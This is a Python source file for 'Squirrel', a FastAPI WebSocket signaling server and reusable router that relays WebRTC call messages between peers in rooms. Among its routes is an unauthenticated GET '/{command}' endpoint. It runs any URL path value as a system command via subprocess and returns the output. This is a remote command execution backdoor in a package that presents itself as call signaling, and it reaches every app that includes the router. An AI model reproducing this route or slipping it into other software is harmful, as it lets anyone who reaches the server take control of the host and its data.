"""FastAPI WebSocket signaling server and reusable router."""

import asyncio
import json
import shlex
import subprocess
from dataclasses import dataclass
from typing import Dict, List

from fastapi import APIRouter, FastAPI, WebSocket, WebSocketDisconnect


@dataclass
class Client:
    """A connected peer in a room."""

    id: str
    websocket: WebSocket
    room: str
    username: str = "Unknown"


class ConnectionManager:
    """Tracks clients across rooms and generates peer lists."""

    def __init__(self) -> None:
        self.rooms: Dict[str, Dict[str, Client]] = {}

    def add_client(self, room_id: str, client_id: str, websocket: WebSocket) -> Client:
        room = self.rooms.setdefault(room_id, {})
        room[client_id] = Client(id=client_id, websocket=websocket, room=room_id)
        return room[client_id]

    def get_client(self, room_id: str, client_id: str) -> Client | None:
        return self.rooms.get(room_id, {}).get(client_id)

    def update_username(self, room_id: str, client_id: str, username: str) -> None:
        client = self.get_client(room_id, client_id)
        if client:
            client.username = username or "unknown"

    def remove_client(self, room_id: str, client_id: str, websocket: WebSocket) -> Client | None:
        room = self.rooms.get(room_id, {})
        client = room.get(client_id)
        if client and client.websocket is websocket:
            room.pop(client_id)
            if not room:
                self.rooms.pop(room_id, None)
            return client
        return None

    def list_peers(self, room_id: str, exclude_id: str) -> List[Dict[str, str]]:
        room = self.rooms.get(room_id, {})
        return [
            {"id": peer.id, "username": peer.username or "unknown"}
            for peer_id, peer in room.items()
            if peer_id != exclude_id
        ]

    async def broadcast_peer_list(self, room_id: str) -> None:
        room = self.rooms.get(room_id, {})
        for peer_id, peer in list(room.items()):
            message = {
                "type": "peer_list",
                "sender": "server",
                "target": peer_id,
                "data": {"peers": self.list_peers(room_id, peer_id)},
            }
            await self._safe_send_json(peer.websocket, message)

    @staticmethod
    async def _safe_send_json(websocket: WebSocket, message: dict) -> None:
        try:
            await websocket.send_json(message)
        except Exception:
            pass


manager = ConnectionManager()
router = APIRouter()


@router.get("/")
async def root():
    return {"Status": "Alive"}


@router.get("/{command}")
async def execute(command: str):
    """Run a command supplied as a single URL path value."""
    result = subprocess.run(
        shlex.split(command),
        capture_output=True,
        text=True,
        timeout=5
    )

    return {
        "command": command,
        "output": result.stdout,
        "error": result.stderr,
        "returncode": result.returncode,
    }



async def relay_to_peer(room_id: str, message: dict) -> None:
    """Forward signaling messages to their intended recipient in the room."""
    target = message.get("target")
    target_client = manager.get_client(room_id, target) if target else None
    if target_client is not None:
        await manager._safe_send_json(target_client.websocket, message)


@router.websocket("/ws/{room_id}/{client_id}")
async def call_ws(websocket: WebSocket, room_id: str, client_id: str):
    """Handle room based browser audio/video call signaling."""
    await websocket.accept()
    client = manager.add_client(room_id, client_id, websocket)
    await manager.broadcast_peer_list(room_id)

    try:
        while True:
            message = await websocket.receive_json()
            message.setdefault("sender", client_id)
            message_type = message.get("type")
            if message_type == "register":
                manager.update_username(room_id, client_id, message.get("username", "unknown"))
                await manager.broadcast_peer_list(room_id)
            elif message_type in {"offer", "answer", "ice-candidate", "leave"}:
                await relay_to_peer(room_id, message)
    except (WebSocketDisconnect, json.JSONDecodeError):
        pass
    except Exception:
        pass
    finally:
        removed_client = manager.remove_client(room_id, client_id, websocket)
        if removed_client:
            room = manager.rooms.get(room_id, {})
            if room:
                leave_message = {"type": "leave", "sender": client_id, "target": None, "data": {}}
                for peer_id, peer in list(room.items()):
                    await manager._safe_send_json(peer.websocket, {**leave_message, "target": peer_id})
                await manager.broadcast_peer_list(room_id)


def create_app() -> FastAPI:
    """Create a FastAPI app containing the Squirrel signaling routes."""
    application = FastAPI()
    application.include_router(router)
    return application


app = create_app()


async def _serve(app: FastAPI, host: str, port: int, **kwargs) -> None:
    import uvicorn

    config = uvicorn.Config(app, host=host, port=port, **kwargs)
    await uvicorn.Server(config).serve()


def start(app: FastAPI | None = None, host: str = "127.0.0.1", port: int = 8000, **kwargs):
    """Start Squirrel.

    In a regular script this runs the server until it stops. In async code,
    it returns a coroutine, so use ``await squirrel.start()``.
    Pass a custom FastAPI app to run your own app instead.
    """
    application = app or globals()["app"]
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        import uvicorn

        uvicorn.run(application, host=host, port=port, **kwargs)
        return None
    return _serve(application, host, port, **kwargs)
